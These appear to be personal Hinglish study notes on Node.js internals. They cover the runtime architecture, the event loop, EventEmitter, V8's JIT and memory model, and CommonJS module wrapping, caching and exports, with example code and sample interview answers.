- **Node APIs / bindings** (fs, http, net, crypto…) connect JavaScript to libuv and the OS.
- The **event loop** runs callbacks in phases: timers → pending callbacks → poll (I/O) → check (setImmediate) → close callbacks, draining `process.nextTick` and Promise microtasks between them.

```js
┌──────────────────────────────────────────────────────┐
│  1. Aapka code (app.js, Express, npm packages)        │  JavaScript
├──────────────────────────────────────────────────────┤
│  2. Node.js core modules (APIs)                       │  JavaScript
│     fs, http, crypto, events, stream, path ...        │
├──────────────────────────────────────────────────────┤
│  3. Node.js bindings (JS ↔ C/C++ ka pul)              │  C++
├───────────────────────────┬──────────────────────────┤
│  4a. V8 engine             │  4b. libuv               │  C++ / C
│  JS chalata hai            │  event loop, thread pool,│
│  call stack, heap, GC, JIT │  async I/O               │
├───────────────────────────┴──────────────────────────┤
│  5. Baaki C/C++ libraries                             │
│  llhttp (HTTP parsing), OpenSSL (crypto/HTTPS),       │
│  zlib (compression), c-ares (DNS), ICU (languages)    │
├──────────────────────────────────────────────────────┤
│  6. Operating System (Windows / Linux / macOS)        │
│  files, network (epoll / kqueue / IOCP), threads      │
└──────────────────────────────────────────────────────┘



fs.readFile('data.txt', 'utf8', (err, data) => console.log(data));


① Aapka code       fs.readFile(...) call kiya
        ↓
② Core module      lib/fs.js: arguments check, callback save
        ↓
③ Binding          C++ binding: "libuv, yeh file padho"
        ↓
④ libuv            kaam THREAD POOL ke ek thread ko diya
        ↓          (main thread turant free → aage ka JS chalta hai)
⑥ OS               thread ne OS se file padhwayi
        ↓
④ libuv            kaam khatam → callback EVENT LOOP ki queue mein
        ↓
④ V8               event loop ne callback MAIN THREAD pe chalaya
        ↓
① Aapka code       console.log(data) ✅



https.get() ka safar alag hai:

Aapka code → http module → binding → libuv
   → dns.lookup (thread pool, c-ares/OS) → IP mila
   → socket OS ko diya (epoll / kqueue / IOCP, thread nahi lagta)
   → OpenSSL encryption karta hai, llhttp response parse karta hai
   → event loop → callback main thread pe



   3. Architecture ke 4 core principles

① Single-threaded JS execution
Saara JavaScript ek main thread pe chalta hai: ek call stack, aur locks ya race conditions ka jhanjhat nahi.

② Non-blocking I/O
I/O kaam (file, network, DB) main thread khud nahi karta. Thread pool ya OS ko de deta hai aur aage badh jaata hai.

③ Event loop
libuv ka loop baar baar dekhta hai ki koi kaam khatam hua ya nahi, aur uska callback main thread pe chalata hai. Phases: timers → pending → poll → check → close, aur har callback ke beech microtasks (nextTick, promises).

④ Event-driven
Sab kuch events pe chalta hai: request aayi, data aaya, file padh li. EventEmitter iska base hai (http.Server, streams aur process sab EventEmitter hain).


Request lifecycle (Express server)
app.get('/user/:id', async (req, res) => {
  const user = await db.findUser(req.params.id);   // DB query
  res.json(user);
});
1. Browser request bhejta hai     → OS socket pe data aata hai (epoll / IOCP)
2. Event loop (poll phase)        → "naya data aaya" → llhttp HTTP parse karta hai
3. Main thread                    → Express route handler chalta hai
4. db.findUser()                  → query DB socket pe bheji (OS), main thread FREE
   ⏳ is beech main thread doosri requests sambhalta hai
5. DB ka jawab aaya               → event loop → promise resolve (microtask)
6. Main thread                    → res.json(user) → OS socket se response wapas
```
```js
Node mein: EventEmitter
Node ka core module events yeh pattern deta hai:

const EventEmitter = require('events');

const order = new EventEmitter();

// 1. Listener register karo: "jab 'placed' ho, yeh karna"
order.on('placed', (item) => {
  console.log(`📧 Email bheja: ${item} ka order mil gaya`);
});

order.on('placed', (item) => {
  console.log(`📦 Inventory se ${item} kam kiya`);
});

// 2. Event emit karo (trigger)
order.emit('placed', 'Laptop');
Output:

📧 Email bheja: Laptop ka order mil gaya
📦 Inventory se Laptop kam kiya


Main methods:

Method	Kaam
on(event, fn)	Listener jodo (har baar chalega)
once(event, fn)	Sirf pehli baar chalega
emit(event, data)	Event trigger karo
off(event, fn)	Listener hatao

Fayda: emit karne wale ko pata hi nahi ki kaun sun raha hai. Kal SMS bhejna ho, to bas ek naya on('placed') jod do; order wala code chhoona hi nahi padega. Isko loose coupling kehte hain.

3. Node ka core khud event-driven hai

Aap roz yeh use karte ho bina jaane:

// HTTP server: har request ek EVENT hai
const server = http.createServer();
server.on('request', (req, res) => res.end('Hi'));   // createServer(cb) andar yahi karta hai
server.on('listening', () => console.log('Server ready'));

// Streams: data tukdon mein aata hai, har tukda ek EVENT
const stream = fs.createReadStream('big.txt');
stream.on('data', (chunk) => console.log('Chunk aaya:', chunk.length));
stream.on('end',  () => console.log('File khatam'));
stream.on('error', (err) => console.log('Error:', err.message));

// Process ke events
process.on('exit', () => console.log('Bye'));

http.Server, streams, process aur sockets sab EventEmitter hi hain.

4. Event-driven aur event loop: dono ka rishta

Yeh do alag cheezein hain, lekin saath kaam karti hain:

Event-driven = DESIGN / soch  → "events pe react karo"
Event loop   = MECHANISM      → woh engine jo events ko pakad ke handlers chalata hai
  Duniya mein kuch hua             Event loop                Aapka handler
 (request aayi, file padh li) ──► (queue se uthaata hai) ──► (main thread pe chalta hai)

Event-driven + non-blocking I/O + event loop, yeh teeno mil ke Node ko itna efficient banate hain. Ek thread bina wait kiye hazaaron events sambhal leta hai.


5. ⚠️ Interview trap: kya emit async hai?

Nahi! emit synchronous hai.

const e = new EventEmitter();
e.on('hi', () => console.log('2. Listener'));

console.log('1. Pehle');
e.emit('hi');
console.log('3. Baad mein');

Output: 1 → 2 → 3 (order maintain hua)

emit listeners ko turant, usi waqt, ek ke baad ek chalata hai. Event-driven ka matlab async nahi hota. Async tab hota hai jab event I/O se aata hai (jaise stream.on('data')), kyunki woh event loop ke through aata hai.

Doosra trap: error event.

e.emit('error', new Error('Oops'));  // agar 'error' ka listener nahi hai → app CRASH 💥

Isliye hamesha .on('error', ...) lagao.


"Event-driven means the program's flow is decided by events, like an incoming request, a finished file read or a timer, instead of a fixed sequence. You register listeners for events, and when an event is emitted, its listeners run. In Node, this is built on the EventEmitter class: you use on to subscribe and emit to trigger. Most of Node's core, like HTTP servers, streams and process, extends EventEmitter. Combined with the event loop and non-blocking I/O, this lets a single thread react to thousands of events efficiently. One important detail: emit itself is synchronous and calls listeners in registration order, and an unhandled error event crashes the process."
```

## What is V8 Engine
V8 is Google’s open-source JavaScript and WebAssembly engine, written in C++, that parses, compiles, and executes JavaScript code.
V8 engine kya hai?

Ek line mein: V8 Google ka banaya JavaScript engine hai. Yeh aapke JavaScript code ko machine code mein badalkar CPU pe chalata hai. Yeh C++ mein likha gaya hai.

CPU JavaScript nahi samajhta. Woh sirf machine code (0 aur 1) samajhta hai. V8 translator hai: JS andar, machine code bahar.

Kahan use hota hai: Google Chrome, Node.js, Microsoft Edge, Deno, Electron apps (VS Code, Slack, Discord).

(Dusre engines: Firefox mein SpiderMonkey, Safari mein JavaScriptCore, aur Bun bhi JavaScriptCore use karta hai.)

```js
"V8 is Google's open-source JavaScript engine, written in C++, used in Chrome and Node.js. It takes JavaScript and compiles it to machine code using JIT compilation. The parser builds an AST, the Ignition interpreter turns it into bytecode and starts running it right away while collecting type feedback, and the TurboFan optimizing compiler turns hot functions into highly optimized machine code. If its type assumptions break, it deoptimizes back to bytecode. V8 also manages the call stack and the memory heap, and uses a generational garbage collector, with a fast scavenger for short-lived objects and mark-sweep-compact for long-lived ones. It uses hidden classes and inline caching to make property access fast. What V8 doesn't provide is the event loop, timers or I/O: in Node those come from libuv and Node's own APIs."
```

# What is JIT compilation
JIT = Just-In-Time Compilation
V8 is Google's JavaScript engine. It parses JavaScript, generates an AST, uses the Ignition interpreter to execute bytecode, collects runtime feedback, and can use the TurboFan optimizing compiler to generate optimized machine code for hot code. This runtime optimization approach is called JIT compilation.

Interpreter: jaldi start hota hai, lekin chalne mein slow
Compiler: start hone mein time leta hai, lekin chalne mein fast
JIT = dono ka best: pehle interpreter se turant chalao, phir jo code baar baar chale, use compile karke fast bana do
```js
function add(a, b) { return a + b; }

for (let i = 0; i < 1e6; i++) add(i, 1);
Pehli kuch calls: Ignition bytecode se chalata hai
V8 notice karta hai: “add bahut chal raha hai, aur hamesha numbers aa rahe hain” 🔥
TurboFan isse sirf numbers ke liye fast machine code bana deta hai
Agar achanak add('a', 'b') aaya, to assumption toota, deoptimize karke wapas slow version pe



V8 objects ko fast kaise karta hai
JS mein objects dynamic hain (kabhi bhi property jod do), jo slow ho sakta hai. V8 andar hi andar har object ke “shape” (hidden class) banata hai. Same shape wale objects ka property access bahut fast hota hai (inline caching se).

// ✅ Achha: same order, same shape → V8 khush, fast
function User(name, age) {
  this.name = name;
  this.age = age;
}
const u1 = new User('Vinay', 25);
const u2 = new User('Raj', 30);    // u1 aur u2 ki hidden class SAME

// ❌ Bura: alag order → alag hidden class → slow
const a = { name: 'A' }; a.age = 1;
const b = { age: 2 };    b.name = 'B';   // order ulta → alag shape

// ❌ Bura: property delete karna
delete u1.age;   // shape bigad gaya → slow mode

Objects ki saari properties constructor mein, ek hi order mein banao
delete se bacho; uski jagah obj.prop = undefined likh sakte ho
Function ko same type ke arguments do (kabhi number, kabhi string mat bhejo)
```


# Stack Vs Heap Memory Management
The Stack stores fixed-size primitive values and execution frames, while the Heap stores dynamic, complex reference types (objects, arrays, functions).

V8 manages JavaScript memory mainly through the heap and garbage collection. Objects are allocated on the heap, and V8 uses reachability from GC roots to determine which objects are still alive. It uses generational garbage collection, where short-lived objects are handled in the young generation and long-lived objects can be promoted to the old generation. Unreachable objects are eventually reclaimed by the garbage collector.
```js


Stack: chhoti, fixed-size, fast memory. Function calls aur simple values yahan rehti hain. Kaam khatam hote hi apne aap saaf ho jaati hai.
Heap: badi, flexible memory. Objects, arrays, functions yahan rehte hain. Garbage Collector saaf karta hai.


let age = 25;

let user = {
  name: "Priti",
  age: 25
};
```
```js
Call Stack
┌──────────────┐
│ age → 25               │
│ user → reference   ─────┐
└──────────────┘         │
                                         ▼
                                        Heap
                            ┌─────────────┐
                            │ {                        │
                            │ name:Priti          │
                            │ age:25                │
                            │ }                        │
                            └─────────────┘




function createUser() {
  let age = 25;                        // primitive → stack
  let name = 'Vinay';                  // string → heap (stack mein reference)
  let user = { name: name, age: age }; // object → HEAP, 'user' (address) → stack
  return user;
}
const u = createUser();


Jab createUser() khatam hota hai, uska stack frame turant hat jaata hai (age aur user variables gaye). Lekin heap ka object zinda rehta hai, kyunki u abhi bhi uska address rakhta hai.

3. Sabse important interview concept: copy by value vs reference
Primitive: value copy hoti hai (stack)

let a = 10;
let b = a;   // value ki COPY bani
b = 20;
console.log(a); // 10 ✅ (a pe koi asar nahi)
STACK:  a = 10    b = 20   (do alag dabbe)
Object: reference (address) copy hota hai

let obj1 = { name: 'Vinay' };
let obj2 = obj1;      // address ki copy, object ki NAHI
obj2.name = 'Raj';
console.log(obj1.name); // 'Raj' 😱 (dono ek hi object dekh rahe hain)
STACK:  obj1 = 0x01 ──┐
        obj2 = 0x01 ──┴──► HEAP 0x01: { name: 'Raj' }
React developer ke liye yahi wajah hai ki state.push(x) kaam nahi karta. Reference same rehta hai, to React ko change dikhta hi nahi. Isliye naya object ya array banate ho:

setItems([...items, newItem]);  // naya array → naya address → React re-render karta hai




Comparison:

{ a: 1 } === { a: 1 }  // false (do alag heap objects, alag address)
const x = { a: 1 }; const y = x;
x === y                // true (same address)


Stack overflow: stack ka size fixed hai (Node mein lagbhag ~1 MB, yaani kuch hazaar frames). Recursion ka koi end na ho to:


 Heap ki details: Garbage Collection
V8 reachability check karta hai: kya root (global object, current stack) se is object tak pahuncha ja sakta hai?

let user = { name: 'Vipin' };  // reachable ✅
user = null;                    // ab koi reference nahi → GC hata dega 🗑️


Circular reference bhi saaf hota hai:

function f() {
  const a = {}; const b = {};
  a.ref = b; b.ref = a;   // ek dusre ko point karte hain
}
f(); // function khatam → root se reachable nahi → dono saaf ✅


Closures heap pe kyun?
function counter() {
  let count = 0;          // normally stack pe jaata aur function ke baad mar jaata...
  return () => ++count;
}
const inc = counter();
inc(); inc(); // 1, 2 → count ZINDA hai!

Kyunki inner function count ko use karta hai, V8 count ko heap pe "context" object mein rakhta hai. Isliye closure ke variables function khatam hone ke baad bhi bache rehte hain. Yeh memory leak ka common source bhi hai.


"JavaScript uses two memory areas. The stack is a small, fast, LIFO region that holds function call frames, primitive values and references. A frame is removed as soon as its function returns, so cleanup is automatic, and too-deep recursion causes a stack overflow. The heap is a large, unstructured region for objects, arrays, functions and closures. Variables on the stack only hold a reference to them. That's why primitives are copied by value and objects by reference. Heap memory is freed by V8's garbage collector using mark-and-sweep: anything not reachable from the roots is removed, using a generational approach with young and old spaces. In Node, memory leaks happen when we keep unwanted references alive, like unbounded caches, uncleared timers or listeners that are never removed."
```


## Node.js Modules
A Node.js module is a reusable and encapsulated unit of code that can be imported and used in other parts of an application.

"A module is a reusable, self-contained file of code with its own scope. Its variables don't leak into the global scope. Node has two module systems: CommonJS, the original, which uses require and module.exports and loads synchronously, and ES Modules, the standard, which uses import and export and is statically analyzed and asynchronous. There are three kinds of modules: core (built-in, like fs), local (your own files) and third-party (from npm). Node caches a module after its first load, so requiring it again returns the same instance."

1. Why modules exist

Without modules, every variable in every file would share one global scope. That leads to name collisions and code that's hard to maintain. Modules give each file its own private scope, and you choose what to expose.


```js
💡 The node: prefix (require('node:fs')) is the modern style. It makes clear the module is built in and can't be confused with an npm package of the same name.

CommonJS (CJS): the original system
// math.js
const PI = 3.14;                       // private: not exported
function add(a, b) { return a + b; }
function sub(a, b) { return a - b; }

module.exports = { add, sub };         // public API
// app.js
const { add, sub } = require('./math');
console.log(add(2, 3)); // 5
console.log(PI);        // ❌ ReferenceError: it's private to math.js


🔥 How it works internally: the module wrapper
Before running your file, Node wraps it in a function:

(function (exports, require, module, __filename, __dirname) {
  // ← your file's code goes here
});



Why is each file's scope private? It's inside a function.
Where do require, module, __dirname and __filename come from? They're function parameters, not globals.
Why is top-level this equal to {}? The wrapper is called with this = module.exports.
Why can you write return at the top level of a CJS file? It's inside a function.
Why are __dirname and __filename missing in ESM? ESM doesn't use this wrapper.



// math.js
var secretKey = 'abc123';          // private
function logCall(name) { ... }     // private (export nahi kiya)
function add(a, b) { ... }
module.exports = { add };          // sirf yeh public
// app.js
const math = require('./math');
console.log(math.add(2, 3));
console.log(typeof secretKey);          // math.js ka variable dikhta hai?
console.log(globalThis.secretKey);      // global bana?
var secretKey = 'app.js has its own secretKey';  // same naam, clash hoga?

Rule: to export a single thing (a class or function), always use module.exports.

// output
//   [math.js] add() called
// add(2, 3) = 5
// typeof secretKey in app.js : undefined      ← math.js ka variable nahi dikha
// typeof logCall   in app.js : undefined      ← private function nahi dikha
// math.secretKey             : undefined      ← export nahi kiya to nahi mila
// globalThis.secretKey       : undefined      ← top-level var bhi global nahi bana
// secretKey in app.js        : app.js has its own secretKey   ← koi clash nahi


Poora math.js ek function ke andar hai, to secretKey us function ka local variable hai. Jaise kisi aur function ke local variable aap bahar se nahi dekh sakte, waise hi yahan bhi.
Browser se farak: browser <script> mein top-level var secretKey → window.secretKey ban jaata. Node mein nahi banta.

(function (exports, require, module, __filename, __dirname) {
  // aapka poora file code
  // local hoga / 
  // secreatKey variable is wrapper ka 
});

require('module').wrapper            // Proof 1: Node khud wrapper dikhata hai
arguments.length                     // Proof 2: arguments sirf function ke andar hota hai
arguments[1] === require             // Proof 3: 5 arguments = 5 magic names
'require' in globalThis              // Proof 4: yeh global object pe nahi hain


// output 
Node wrapper start : (function (exports, require, module, __filename, __dirname) {
Node wrapper end   : });            ← Node ne khud apna wrapper dikha diya 😎

arguments.length   : 5              ← top level pe bhi 'arguments' hai → hum function ke andar hain
arguments[0] === exports    : true
arguments[1] === require    : true
arguments[2] === module     : true
arguments[3] === __filename : true
arguments[4] === __dirname  : true  ← paancho exactly wahi parameters

"require" in globalThis    : false  ← global NAHI hai
"__dirname" in globalThis  : false  ← global NAHI hai
"setTimeout" in globalThis : true   ← yeh asli global hai (farak dekho)

__filename : C:\Users\priti\Claude Code\Node.js\module-wrapper-demo\2-wrapper-params.js
__dirname  : C:\Users\priti\Claude Code\Node.js\module-wrapper-demo

Kyun: Yeh variables function parameters hain, isliye bina import ke milte hain. Aur kyunki har file ka apna wrapper call hota hai, har file ko apna __dirname milta hai (us file ka folder). Agar yeh global hote, to sab files ka ek hi __dirname hota.

Proof 2 sabse strong hai: arguments keyword sirf normal function ke andar exist karta hai. File ke top level pe uska milna hi saabit karta hai ki code ek function ke andar chal raha hai.


// Top-level this {} kyun hai?


Node wrapper ko aise call karta hai:

wrapper.call(module.exports, exports, require, module, __filename, __dirname);
//           ↑ pehla argument "this" ban jaata hai
Asli output:

this                     : {}
this === module.exports  : true     ← this = module.exports
this === exports         : true     ← exports bhi wahi object
this === globalThis      : false    ← browser ki tarah window/global nahi

after adding a, b, c     : { a: 1, b: 2, c: 3 }   ← this.a, exports.b, module.exports.c
                                                     teeno EK hi object mein gaye

this inside normal function is global? : true     ← normal function mein this alag hai
this inside arrow function is module.exports? : true  ← arrow bahar ka this leta hai

after module.exports = {...}
this === module.exports  : false    ← ⚠️ link toot gaya
this still holds         : { a: 1, b: 2, c: 3 }   ← this purane object pe atka hai
Kyun: this, exports aur module.exports, teeno ek hi object ke 3 naam hain (heap ka ek object, stack pe 3 references, jaise Stack vs Heap mein padha tha).

⚠️ Interview trap (output ka last part):

module.exports = { brandNew: true };   // naya object, naya address
Ab module.exports naye object ko point karta hai, lekin this aur exports purane ko. require() hamesha module.exports hi return karta hai, isliye uske baad exports.x = ... likhoge to woh kho jaayega.

exports = { a: 1 };        // ❌ kaam nahi karega (sirf local parameter badla)
module.exports = { a: 1 }; // ✅ sahi


// Top level pe return kyun likh sakte ho?
onsole.log('1. File started');

const featureEnabled = false;
if (!featureEnabled) {
  console.log('2. Feature disabled, returning early from the module');
  module.exports = { enabled: false };
  return;                                  // ✅ allowed!
}

console.log('3. This line is never printed');
Asli output:

1. File started
2. Feature disabled, returning early from the module
                                   ← line 3 kabhi nahi chali
Kyun: Normally function ke bahar return = SyntaxError: Illegal return statement. Lekin yahan aapka code wrapper function ke andar hai, to return bas us function ko khatam karta hai, yaani file ka baaki code skip.

Dhyan do: return ki value ignore hoti hai. return 42 likhne se require() ko 42 nahi milega; usko hamesha module.exports hi milta hai.

Point 5: ESM mein __dirname, __filename kyun nahi hai


typeof __dirname  : undefined
typeof __filename : undefined
typeof require    : undefined
typeof module     : undefined
typeof exports    : undefined      ← paancho gayab (wrapper hi nahi hai)
this              : undefined      ← {} bhi nahi, undefined

import.meta.url      : file:///C:/Users/priti/Claude%20Code/Node.js/module-wrapper-demo/5-esm.mjs
import.meta.filename : C:\Users\...\module-wrapper-demo\5-esm.mjs    ← naya tareeka
import.meta.dirname  : C:\Users\...\module-wrapper-demo

manual __filename : C:\Users\...\5-esm.mjs     ← purana tareeka (har Node version)
manual __dirname  : C:\Users\...\module-wrapper-demo

require via createRequire works : true
top-level await works in ESM


Kyun: ESM (import/export) JavaScript language ka apna feature hai (ECMAScript standard). Engine use native tareeke se load karta hai, Node ke wrapper function ke bina. Wrapper nahi hai, to woh 5 parameters bhi nahi hain, aur this bhi undefined hai (ESM hamesha strict mode mein chalta hai).


Scope phir bhi private hai: ESM mein har file ka apna module scope hota hai. Yeh language mein built-in hai, wrapper ki zarurat nahi.

"Before running a CommonJS file, Node wraps it in a function with five parameters: exports, require, module, __filename and __dirname, and calls it with this set to module.exports. That one wrapper explains several things: each file has private scope because it's a function scope; those five names work without importing because they're parameters, not globals; top-level this is module.exports, which starts as {}; and a top-level return is legal because we're inside a function. ES Modules are a language feature loaded natively without this wrapper, so those five names don't exist there and top-level this is undefined. Instead we use import.meta.url, import.meta.dirname and createRequire."




🔥 How require() works, step by step
Resolve. Find the absolute path. Is it a core module? Does it start with ./, ../ or /? Otherwise, search node_modules folders, walking up the directory tree. It tries the extensions .js, .json and .node, then index.js, then the "main" field in package.json.
Load. Read the file.
Wrap. Put it in the function wrapper.
Evaluate. Run the code synchronously.
Cache. Store it in require.cache.





Module caching: the hidden singleton
// counter.js
let count = 0;
module.exports = { inc: () => ++count };

// app.js
const a = require('./counter');
const b = require('./counter');
a.inc(); a.inc();
console.log(b.inc()); // 3 ← a and b are the SAME object
console.log(a === b); // true

The module code runs only once. This is why a database connection file (db.js) gives you one shared connection everywhere you require it.


Node koi file sirf pehli baar require karne pe chalata hai. Uske baad jitni baar bhi require karo, Node file dobara nahi chalata. Woh pehle wala hi module.exports object wapas de deta hai.

Isliye poori app mein us module ka sirf ek hi copy hota hai. Isi ko singleton kehte hain ("ek hi instance"). "Hidden" isliye, kyunki aapne singleton banane ke liye kuch extra code nahi likha. Node ki caching ne khud bana diya.


// counter.js
let count = 0;                          // private variable (wrapper function ka)
module.exports = { inc: () => ++count }; // inc function 'count' ko closure se yaad rakhta hai

// app.js
const a = require('./counter');   // ① pehli baar
const b = require('./counter');   // ② doosri baar  nhi chalata  pehle wala hi module.exports object wapas de deta hai.
a.inc(); a.inc();                 // ③
console.log(b.inc());             // ④ 3
console.log(a === b);             // ⑤ true



// dry run 
① Pehli baar require('./counter'):

1. Path dhoondha    → C:\...\counter.js
2. Cache check kiya → nahi mila
3. File wrap karke CHALAYI → count = 0 bana, { inc } object bana
4. Cache mein save kiya: require.cache['C:\...\counter.js'] = module
5. module.exports wapas diya → a
② Doosri baar require('./counter'):

1. Path dhoondha    → C:\...\counter.js
2. Cache check kiya → MIL GAYA ✅
3. File dobara NAHI chalayi (count = 0 dobara nahi hua)
4. Wahi purana object wapas diya → b


Memory mein kya hai:

STACK                      HEAP
a ──────┐
        ├──────►  { inc: fn }  ──closure──►  count
b ──────┘         (sirf EK object)          (sirf EK variable)

③ ④ ⑤:

a.inc()  → count = 1
a.inc()  → count = 2
b.inc()  → count = 3   ← b ne bhi wahi count badhaya, kyunki object ek hi hai
a === b  → true        ← same address

Agar caching na hoti, to b ke liye file dobara chalti, naya count = 0 banta, aur b.inc() 1 deta.


file sirf ek baar chalti hai
// counter.js
console.log('⚡ counter.js chal rahi hai');   // kitni baar print hoga?
let count = 0;
module.exports = { inc: () => ++count };
// app.js
require('./counter');
require('./counter');
require('./counter');
Output:

⚡ counter.js chal rahi hai      ← sirf EK baar, 3 baar nahi

Cache khud dekh bhi sakte ho:

console.log(Object.keys(require.cache));
// [ 'C:\\...\\app.js', 'C:\\...\\counter.js' ]



Real-world use: db.js wala example

Database connection banana mehenga hota hai (network, login, time). Har file mein naya connection nahi chahiye.

// db.js
const { Pool } = require('pg');

console.log('🔌 DB pool ban raha hai');   // sirf ek baar print hoga
const pool = new Pool({ connectionString: process.env.DATABASE_URL, max: 10 });

module.exports = pool;


// routes/users.js
const db = require('../db');     // pehli baar → pool bana
db.query('SELECT * FROM users');

// routes/orders.js
const db = require('../db');     // cache se → WAHI pool
db.query('SELECT * FROM orders');


Poori app mein ek hi connection pool share hota hai. Aapne singleton class nahi likhi; module cache ne khud kar diya.


⚠️ Galti: jab har baar naya object chahiye
Singleton hamesha achha nahi. Agar har jagah alag counter chahiye:

// ❌ Yeh sab jagah share hoga
module.exports = { inc: () => ++count };

// ✅ Factory function export karo, aur har call pe naya object banao
module.exports = function createCounter() {
  let count = 0;
  return { inc: () => ++count };
};


const createCounter = require('./counter');
const a = createCounter();
const b = createCounter();
a.inc(); a.inc();
console.log(b.inc()); // 1 ✅ (alag count)
console.log(a === b); // false
Rule: object export karoge to shared milega. Function (ya class) export karke call karoge to naya milega.

Bug ka example: agar cart.js mein let items = [] export kiya, to server pe saare users ki cart ek hi ho jaayegi 😱. Kyunki server ek hi process hai aur module ek hi baar chala.



a) Cache ka key = file ka poora (resolved) path

require('./counter');
require('./counter.js');
require('../app/counter');   // agar yeh same file hai

Teeno ek hi file pe resolve hote hain, to ek hi cache entry. Lekin agar path alag resolve ho (jaise node_modules mein do alag versions ka same package), to do alag instances ban jaate hain. Yeh "hidden singleton" ka toot jaana hai, aur ek real bug source hai.


b) Cache clear karna (testing mein kabhi kabhi):

delete require.cache[require.resolve('./counter')];
const fresh = require('./counter');   // file dobara chalegi, count = 0


c) ESM mein bhi caching hoti hai. import bhi module ko ek hi baar evaluate karta hai. Lekin ESM mein require.cache nahi hai, to manually clear nahi kar sakte.

d) Circular dependency: a.js → b.js → a.js. Caching ki wajah se infinite loop nahi hota. b.js ko a.js ka adha bana hua (partial) module.exports milta hai, jo bugs la sakta hai.



Sahi: { } (object literal) jab bhi chalta hai, naya object banata hai.

Asli point: sawaal yeh nahi ki { } naya object banata hai ya nahi. Sawaal yeh hai ki woh line kitni baar chalti hai.

1. Version 1: line sirf EK baar chalti hai
// counter.js
let count = 0;
module.exports = { inc: () => ++count };   // ← yeh line kab chalti hai?
Yeh line file ke top level pe hai. File sirf pehli require pe chalti hai (module caching). To yeh { } poori app mein sirf ek baar chala, aur ek hi object bana.

const a = require('./counter');  // file chali → { } EK baar bana → cache mein gaya
const b = require('./counter');  // file NAHI chali → { } dobara NAHI bana → cache wala diya
require object nahi banata. Woh sirf cache se wahi object utha ke deta hai. { } likha zaroor hai, par dobara execute hi nahi hota.

2. Version 2: line HAR CALL pe chalti hai
module.exports = function createCounter() {
  let count = 0;
  return { inc: () => ++count };   // ← yeh line function ke ANDAR hai
};
Yahan bhi file sirf ek baar chalti hai, aur cache mein ek hi function jaata hai. Lekin { } aur let count = 0 function ki body ke andar hain, aur function ki body har call pe chalti hai:

const createCounter = require('./counter');  // cache se wahi function
const a = createCounter();   // body chali → naya count + naya { }
const b = createCounter();   // body FIR chali → naya count + naya { }





Maan lo hum har baar naya object bana bhi dein, lekin count bahar hi rehne dein:

let count = 0;                                     // ← module level, sirf EK
module.exports = () => ({ inc: () => ++count });   // har call pe naya object ✅


const make = require('./counter');
const a = make();
const b = make();

console.log(a === b);   // false ✅ (objects alag hain)
a.inc(); a.inc();
console.log(b.inc());   // 3 ❌ (phir bhi share ho raha hai!)


Objects alag hain, phir bhi count share hua! Kyunki dono inc functions ek hi count variable ko closure se pakde hue hain.


Version 2 mein let count = 0 bhi function ke andar hai, to har call pe naya count bhi banta hai:

a ──► { inc } ──closure──► count #1
b ──► { inc } ──closure──► count #2



"exports is just a shortcut that initially points to the same object as module.exports, and require() always returns module.exports. So adding properties through either one works, because we're changing the shared object. But if we reassign exports to a new object, we only change a local variable, and module.exports stays an empty object, so the export is lost. To export a single function, a class or a new object, we must assign to module.exports. Mixing both is a common bug: anything added to exports before module.exports is reassigned disappears. So I just use module.exports consistently."

Yaad rakhne ki line: "require() sirf module.exports dekhta hai. exports bas uska shortcut hai: property jodo ✅, reassign karo ❌."

exports.add = (a, b) => a + b;     // ① purane object mein gaya

module.exports = {                 // ② naya object, purana phenk diya
  sub: (a, b) => a - b,
};

exports.mul = (a, b) => a * b;     // ③ yeh bhi purane object mein gaya



exports = {
  add: (a, b) => a + b,
  name: 'case3',
};//same object? false              ← link toot gaya


// property add krna 
module.exports.add = (a, b) => a + b;
module.exports.name = 'case2';


// math.js
const add = (a, b) => a + b;
const sub = (a, b) => a - b;
module.exports = { add, sub };

// app.js
const { add, sub } = require('./math');   // destructuring
add(2, 3);






Case A: object export karo, seedha use karo

📁 caseA-counter.js

let count = 0;                 // EK baar bana

module.exports = {
  inc: () => ++count,
  get: () => count,
};

Use kaise karein (app.js):

const a1 = require('./caseA-counter');  // ⚠️ () NAHI lagana, yeh object hai
const a2 = require('./caseA-counter');

a1.inc();   // 1
a1.inc();   // 2
a2.inc();   // 3 ← a2 ne a1 ka count dekha

Asli output:

   ⚡ caseA-counter.js file is running     ← sirf EK baar chali
a2.inc()  -> 3
a1 === a2 -> true                          ← same object
Case B: function export karo, call karke object lo

📁 caseB-counter.js

let count = 0;                       // phir bhi EK baar bana (top level)

module.exports = () => ({            // function export
  inc: () => ++count,
  get: () => count,
});

Use kaise karein:

const makeB = require('./caseB-counter');  // yeh FUNCTION hai
const b1 = makeB();                        // ✅ () lagake call karo
const b2 = makeB();

b1.inc();   // 1
b1.inc();   // 2
b2.inc();   // 3 ❌ phir bhi share

Asli output:

b2.inc()  -> 3        ← count share ho gaya ❌
b1 === b2 -> false    ← lekin objects ALAG hain!

Yahi aapke sawaal ka jawab hai: objects naye bane (false), phir bhi count 3 aaya, kyunki count ek hi hai.

Case C: factory, sab kuch function ke andar ✅

📁 caseC-counter.js

module.exports = function createCounter(start = 0) {
  let count = start;          // HAR CALL pe naya

  return {
    inc: () => ++count,
    get: () => count,
  };
};

Use kaise karein:

const createCounter = require('./caseC-counter');  // factory function
const c1 = createCounter();       // naya counter (0 se)
const c2 = createCounter();       // ek aur naya counter (0 se)
const c3 = createCounter(100);    // 100 se shuru (factory options le sakti hai)

c1.inc();   // c1: 1
c1.inc();   // c1: 2
c2.inc();   // c2: 1 ✅ apna alag count
c3.inc();   // c3: 101

Asli output:

c2.inc()  -> 1        ← ✅ c1 ka asar nahi
c3.inc()  -> 101
c1.get()  -> 2        ← ✅ c1 pe bhi c2 ka asar nahi
c1 === c2 -> false
same factory function? -> true   ← 👀 dhyan do

Last line important hai: createCounter function khud cache mein hai, to woh singleton hai (ek hi function). Lekin woh jo return karta hai, woh har baar naya hai. Caching file ki hoti hai, function ke result ki nahi.

```
Node.js Modules
│
├── 1. Built-in / Core
├── 2. User-defined / Local
└── 3. Third-party

# What is Built-in modules ?

Built-in modules are modules provided by Node.js itself that offer common functionality such as file-system access, networking, cryptography, and operating-system interaction without requiring external installation.

Node.js Built-in Modules
│
├── fs       → File System
├── http     → HTTP server
├── path     → File paths
├── os       → Operating System
├── events   → Event handling
├── crypto   → Cryptography
├── stream   → Data streams
└── url      → URL handling

```js
Built-in modules kya hain?

Ek line mein: Built-in modules (jinhe core modules bhi kehte hain) woh modules hain jo Node.js ke saath hi aate hain. Inhe npm install nahi karna padta. Bas require karo aur use karo.
```

 #   User-defined / Local
 User-defined modules are modules created by the developer for a specific application, while third-party modules are externally developed packages installed through a package manager such as npm.
